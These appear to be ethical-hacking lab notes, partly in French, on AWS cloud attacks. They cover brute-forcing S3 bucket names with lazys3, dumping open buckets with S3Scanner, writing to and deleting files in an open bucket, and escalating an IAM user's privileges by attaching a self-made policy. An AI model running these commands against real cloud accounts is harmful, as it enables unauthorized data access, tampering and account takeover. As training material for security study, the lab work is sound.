## Tâche 1 : Énumérer les compartiments S3 à l'aide de lazys3
Lazys3 est un outil de script Ruby utilisé pour forcer brutalement les compartiments AWS S3 à l'aide de différentes permutations. Cet outil obtient les compartiments S3 accessibles au public et vous permet également de rechercher les compartiments S3 d'une entreprise spécifique en saisissant le nom de l'entreprise. 

`type cd lazys3`
`type ruby lazys3.rb and press Enter.`
`Press Ctrl+Z to stop the script.`
`You can search the S3 buckets of specific company. To do so, type ruby lazys3.rb [Company] and press Enter.`

## Tâche 2 : Énumérer les compartiments S3 à l'aide de S3Scanner 
S3Scanner est un outil qui trouve les compartiments S3 ouverts et vide leur contenu. Il prend une liste de noms de compartiments à vérifier en entrée. Les compartiments S3 trouvés sont sortis dans un fichier. L'outil vide ou répertorie également le contenu des compartiments "ouverts" localement. 

`cd S3Scanner`

`pip3 install -r requirements.txt and press Enter`

`type python3 ./s3scanner.py sites.txt and press Enter`

Dump all open buckets and log both open and closed buckets in found.txt:

python3 ./s3scanner.py --include-closed --out-file found.txt --dump names.txt

Just log open buckets in the default output file (buckets.txt):

python3 ./s3scanner.py names.txt

Save the file listings of all open buckets to a file:

python ./s3scanner.py --list names.txt

## Tâche 1 : Exploiter les compartiments S3 ouverts à l'aide de l'AWS CLI 
L'interface de ligne de commande (CLI) AWS est un outil unifié pour la gestion des services AWS. Avec un seul outil à télécharger et à configurer, vous pouvez contrôler plusieurs services AWS à partir de la ligne de commande et les automatiser via des scripts.

* type pip3 install awscli

* type aws --help

* type aws configure and press Enter.

It will ask for the following details:
    AWS Access Key ID
    AWS Secret Access Key
    Default region name
    Default output format


* type aws s3 ls s3://[Bucket Name] (here, Bucket Name is certifiedhacker1) and press Enter.

Let us try to move the Hack.txt file to the certifiedhacker1 bucket. In the terminal window, type aws s3 mv Hack.txt s3://certifiedhacker1 and press Enter.

Let us delete the Hack.txt file from the certifiedhacker1 bucket. In the terminal window, type aws s3 rm s3://certifiedhacker1/Hack.txt and press Enter.

## Tâche 1 : escalader les privilèges des utilisateurs IAM en exploitant une stratégie utilisateur mal configurée

Une stratégie est une entité qui, lorsqu'elle est attachée à une identité ou à une ressource, définit ses autorisations. Vous pouvez utiliser l'AWS Management Console, l'AWS CLI ou l'API AWS pour créer des stratégies gérées par le client dans IAM. Les stratégies gérées par le client sont des stratégies autonomes que vous administrez dans votre compte AWS. Vous pouvez ensuite attacher les stratégies aux identités (utilisateurs, groupes et rôles) de votre compte AWS. Si les politiques utilisateur ne sont pas configurées correctement, elles peuvent être exploitées par des attaquants pour obtenir un accès administrateur complet au compte AWS de l'utilisateur cible. 

* type aws configure and press Enter.

After configuring the AWS CLI, we create a user policy and attach it to the target IAM user account to escalate the privileges.

In the terminal window, type vim user-policy.json and press Enter.

![image](https://user-images.githubusercontent.com/66558590/170881627-9463191d-8b36-44a3-b72b-100dfbc9a03b.png)
![image](https://user-images.githubusercontent.com/66558590/170881659-879c7961-0e43-4f80-b23f-f45955922c38.png)


Now, we will attach the created policy (user-policy) to the target IAM user’s account. To do so, type aws iam create-policy --policy-name user-policy --policy-document file://user-policy.json and press Enter.

In the terminal, type aws iam attach-user-policy --user-name [Target Username] --policy-arn arn:aws:iam::[Account ID]:policy/user-policy and press Enter.

Now, type aws iam list-attached-user-policies --user-name [Target Username] and press Enter to view the attached policies of the target user (here, test).

Now that you have successfully escalated the privileges of the target IAM user account, you can list all the IAM users in the AWS environment. To do so, type aws iam list-users and press Enter.

Similarly, you can use various commands to obtain complete information about the AWS environment such as the list of S3 buckets, user policies, role policies, and group policies, as well as to create a new user.

   *  List of S3 buckets: aws s3api list-buckets --query "Buckets[].Name"

   *  User Policies: aws iam list-user-policies

   *  Role Policies: aws iam list-role-policies

   *  Group policies: aws iam list-group-policies

   *  Create user: aws iam create-user


